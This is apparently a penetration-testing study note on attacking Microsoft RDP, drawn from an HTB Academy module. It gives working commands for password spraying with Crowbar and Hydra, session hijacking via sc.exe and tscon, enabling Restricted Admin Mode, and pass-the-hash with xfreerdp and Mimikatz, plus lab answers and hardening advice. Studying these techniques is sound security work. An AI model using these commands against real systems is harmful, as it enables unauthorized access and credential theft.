---
tags:
  - cpts
  - rdp
  - remote-access
  - pass-the-hash
  - session-hijacking
  - network-attacks
date: "2026-08-14"
status: complete
difficulty: intermediate
---

# 🔓 RDP (Remote Desktop Protocol) Attacks

> [!ABSTRACT] Overview
> This document covers **exploitation techniques** against RDP services, focusing on practical attack methodologies from HTB Academy's "Attacking Common Services" module. RDP attacks can lead to **unauthorized remote access, privilege escalation, session hijacking, and lateral movement**.
> 
> > *"Remote Desktop Protocol (RDP) is a proprietary protocol developed by Microsoft which provides a user with a graphical interface to connect to another computer over a network connection. Unfortunately, while RDP greatly facilitates remote administration of distributed IT systems, it also creates another gateway for attacks."*

---

## 🏗️ RDP Attack Methodology

> [!INFO] Attack Chain & Objectives
> **Attack Chain Overview:**
> ```text
> Service Discovery → Authentication Attacks → Session Exploitation → Privilege Escalation → Lateral Movement
> ```
> 
> **Key Attack Objectives:**
> - **Password spraying** to avoid account lockouts.
> - **Session hijacking** for privilege escalation without needing the user's password.
> - **Pass-the-Hash (PtH) attacks** using NT hashes (requires Restricted Admin Mode).
> - **GUI access** to Windows systems for interactive exploitation.
> - **Credential dumping** from active RDP sessions (LSASS/memory).

---

## 📍 Service Discovery & Enumeration

> [!EXAMPLE] Default RDP Port Detection & Advanced Scanning
> ```bash
> # Default RDP port: TCP/3389
> nmap -Pn -p3389 192.168.2.143
> 
> # Comprehensive RDP scan with scripts
> nmap -Pn -sV -sC -p3389 192.168.2.143
> 
> # RDP version/NTLM info detection (Extracts Domain/Hostname)
> nmap -p3389 --script rdp-ntlm-info 192.168.2.143
> 
> # Check for common vulnerabilities (e.g., BlueKeep CVE-2019-0708)
> nmap -p3389 --script rdp-vuln-* 192.168.2.143
> ```

> [!CHECK] Key Information to Extract
> - **RDP service version:** Maps to specific Windows versions.
> - **Authentication methods:** NLA (Network Level Authentication) status.
> - **Certificate information:** Self-signed vs. CA (helps identify domain membership).
> - **Domain membership:** Extracted via NTLM info scripts (NetBIOS domain name).

---

## ⚔️ Authentication Attacks

> [!INFO] Password Spraying vs. Brute Force
> **Why Password Spraying?**
> - **Traditional brute force:** High risk of account lockout.
> - **Password spraying:** Single password against multiple users.
> - **Goal:** Avoid triggering password policy restrictions (e.g., 3 attempts max).

> [!EXAMPLE] Crowbar Password Spraying
> ```bash
> # Single password against user list
> crowbar -b rdp -s 192.168.220.142/32 -U users.txt -c 'password123'
> 
> # Target multiple hosts (subnet)
> crowbar -b rdp -s 192.168.1.0/24 -U usernames.txt -c 'Spring2024!'
> ```
> **Expected successful output:**
> ```text
> 2022-04-07 15:35:52 RDP-SUCCESS : 192.168.220.142:3389 - administrator:password123
> ```

> [!EXAMPLE] Hydra Password Spraying
> ```bash
> # Single password against username list (reduce threads for RDP!)
> hydra -L usernames.txt -p 'password123' -t 1 -W 3 192.168.2.143 rdp
> 
> # Multiple targets with delay
> hydra -L usernames.txt -p 'Spring2024!' -M targets.txt -t 4 -W 5 rdp
> ```
> *⚠️ Warning: RDP servers often drop connections or block IPs if too many parallel connections are attempted. Always use `-t 1` to `-t 4` and add delays (`-W`).*

---

## 🔗 RDP Connection Methods

> [!EXAMPLE] rdesktop Client (Legacy)
> ```bash
> # Basic connection
> rdesktop -u admin -p password123 192.168.2.143
> 
> # Full screen with clipboard and sound redirection
> rdesktop -u administrator -p password123 -f -r sound:local -r clipboard:PRIMARYCLIPBOARD 192.168.2.143
> ```

> [!EXAMPLE] xfreerdp Client (Modern & Recommended)
> ```bash
> # Modern FreeRDP connection
> xfreerdp /u:administrator /p:password123 /v:192.168.2.143
> 
> # With dynamic resolution, clipboard, and ignoring cert errors
> xfreerdp /u:admin /p:password123 /v:192.168.2.143 /dynamic-resolution /clipboard /cert-ignore
> ```

---

## 👤 Protocol Specific Attacks

### 1. RDP Session Hijacking

> [!ATTENTION] Attack Prerequisites
> - ✅ **Local Administrator** privileges on the target machine.
> - ✅ **Another user** currently connected via RDP.
> - ✅ **SYSTEM-level access** capability (via PsExec, Mimikatz, or Service creation).
> - *Note: Mostly applicable to Windows Server 2016 and earlier (patched/mitigated in newer builds).*

> [!EXAMPLE] HTB Academy Session Hijacking Execution
> **Step 1: Identify Active Sessions**
> ```cmd
> C:\htb> query user
>  USERNAME              SESSIONNAME        ID  STATE   IDLE TIME  LOGON TIME
> >juurena               rdp-tcp#13          1  Active          7  8/25/2021 1:23 AM
>  lewen                 rdp-tcp#14          2  Active          *  8/25/2021 1:28 AM
> ```
> 
> **Step 2: Create & Start Hijacking Service (Requires Admin/SYSTEM)**
> ```cmd
> # Create Windows service to run tscon (Target ID 2 to our Session rdp-tcp#13)
> C:\htb> sc.exe create sessionhijack binpath= "cmd.exe /k tscon 2 /dest:rdp-tcp#13"
> [SC] CreateService SUCCESS
> 
> # Start the service (executes as SYSTEM)
> C:\htb> net start sessionhijack
> # Result: Your current session instantly switches to 'lewen's desktop without their password!
> ```
> 
> **Alternative (Direct via PsExec/Mimikatz):**
> ```cmd
> psexec -s cmd.exe
> tscon 2 /dest:rdp-tcp#13
> ```

### 2. RDP Pass-the-Hash (PtH) Attack

> [!ATTENTION] PtH Prerequisites & Limitations
> - ⚠️ **Restricted Admin Mode** must be **enabled** on the target.
> - ⚠️ Only works with **NT hashes** (not NTLMv2 challenge/responses).
> - ⚠️ Target must allow RDP connections and the user must have RDP rights.

> [!EXAMPLE] Enable Restricted Admin Mode (If you have admin access)
> ```cmd
> # Enable Restricted Admin Mode via Registry
> C:\htb> reg add HKLM\System\CurrentControlSet\Control\Lsa /t REG_DWORD /v DisableRestrictedAdmin /d 0x0 /f
> ```

> [!EXAMPLE] PtH Execution with xfreerdp
> ```bash
> # Pass-the-Hash using the /pth flag
> xfreerdp /v:192.168.220.152 /u:lewen /pth:300FF5E89EF33F83A8146C10F5AB9BB9
> ```

> [!EXAMPLE] Alternative PtH via Mimikatz (Windows)
> ```text
> mimikatz # sekurlsa::pth /user:lewen /domain:corp /ntlm:300FF5E89EF33F83A8146C10F5AB9BB9 /run:"mstsc /restrictedadmin"
> ```

---

## 🎯 HTB Academy Lab Scenarios

> [!SUCCESS] Scenario 1: Initial RDP Access
> **Task:** Connect to `10.129.203.13` with `htb-rdp:HTBRocks!` and find the file on the Desktop.
> **Action:** `xfreerdp /u:htb-rdp /p:HTBRocks! /v:10.129.203.13 /cert-ignore`
> **Answer:** `pentest-notes.txt`

> [!SUCCESS] Scenario 2: Registry Key Knowledge
> **Question:** Which registry key needs to be changed to allow Pass-the-Hash with RDP?
> **Answer:** `DisableRestrictedAdmin` (Set to `0` in `HKLM\System\CurrentControlSet\Control\Lsa`).

> [!SUCCESS] Scenario 3: Administrator Access
> **Task:** Connect via RDP with the Administrator account and find `flag.txt`.
> **Vectors:** 
> 1. Password spray against Administrator.
> 2. Pass-the-Hash if the NT hash was previously dumped.
> 3. Session hijacking if another admin is currently logged in.

---

## 📋 RDP Attack Checklist & Defense

> [!TODO] Comprehensive Testing Checklist
> **Discovery & Enumeration:**
> - [ ] Port scanning (TCP/3389 or custom ports).
> - [ ] NLA status and Domain membership extraction (`rdp-ntlm-info`).
> 
> **Authentication Attacks:**
> - [ ] Password spraying (Crowbar/Hydra with low threads).
> - [ ] Default/Common credentials testing.
> 
> **Post-Authentication & Advanced:**
> - [ ] Session enumeration (`query user`) and Hijacking (`tscon`).
> - [ ] Pass-the-Hash (if Restricted Admin Mode is enabled).
> - [ ] Credential dumping from active sessions (LSASS).

> [!CHECK] Defense & Mitigation Strategies
> **RDP Security Hardening:**
> - **Network Level Authentication (NLA):** Mandatory for all RDP connections to prevent pre-auth DoS and mitigate some exploits.
> - **Strong MFA:** Require Multi-Factor Authentication for all remote access.
> - **IP Restrictions:** Whitelist authorized source IPs via Windows Firewall or edge firewalls.
> - **VPN Requirements:** Never expose RDP (3389) directly to the internet; require VPN.
> 
> **Registry & Monitoring:**
> - **Disable Restricted Admin:** If PtH is a concern and NLA is enforced, ensure `DisableRestrictedAdmin` is not set to 0.
> - **Event Monitoring:** Track Event ID **4624** (Logon Type 10 for RDP), **4625** (Failed Logons), and **4778/4779** (Session reconnects/disconnects).
> - **Alert on `tscon`:** Monitor for unusual `sc.exe create` or `tscon.exe` executions from non-admin contexts.

---

## 🔑 Key Takeaways

> [!TLDR] Summary
> - **Password Spraying:** Always use low thread counts (`-t 1`) and delays (`-W 3`) with Hydra/Crowbar to avoid locking out accounts or crashing the RDP service.
> - **Session Hijacking:** If you gain local SYSTEM/Admin rights on a machine with active RDP sessions, you can hijack them using `tscon` without needing the user's password.
> - **Pass-the-Hash:** RDP PtH is highly effective for lateral movement but strictly requires **Restricted Admin Mode** to be enabled on the target.
> - **Defense:** NLA, MFA, and keeping RDP behind a VPN are the most critical controls to prevent external RDP compromise.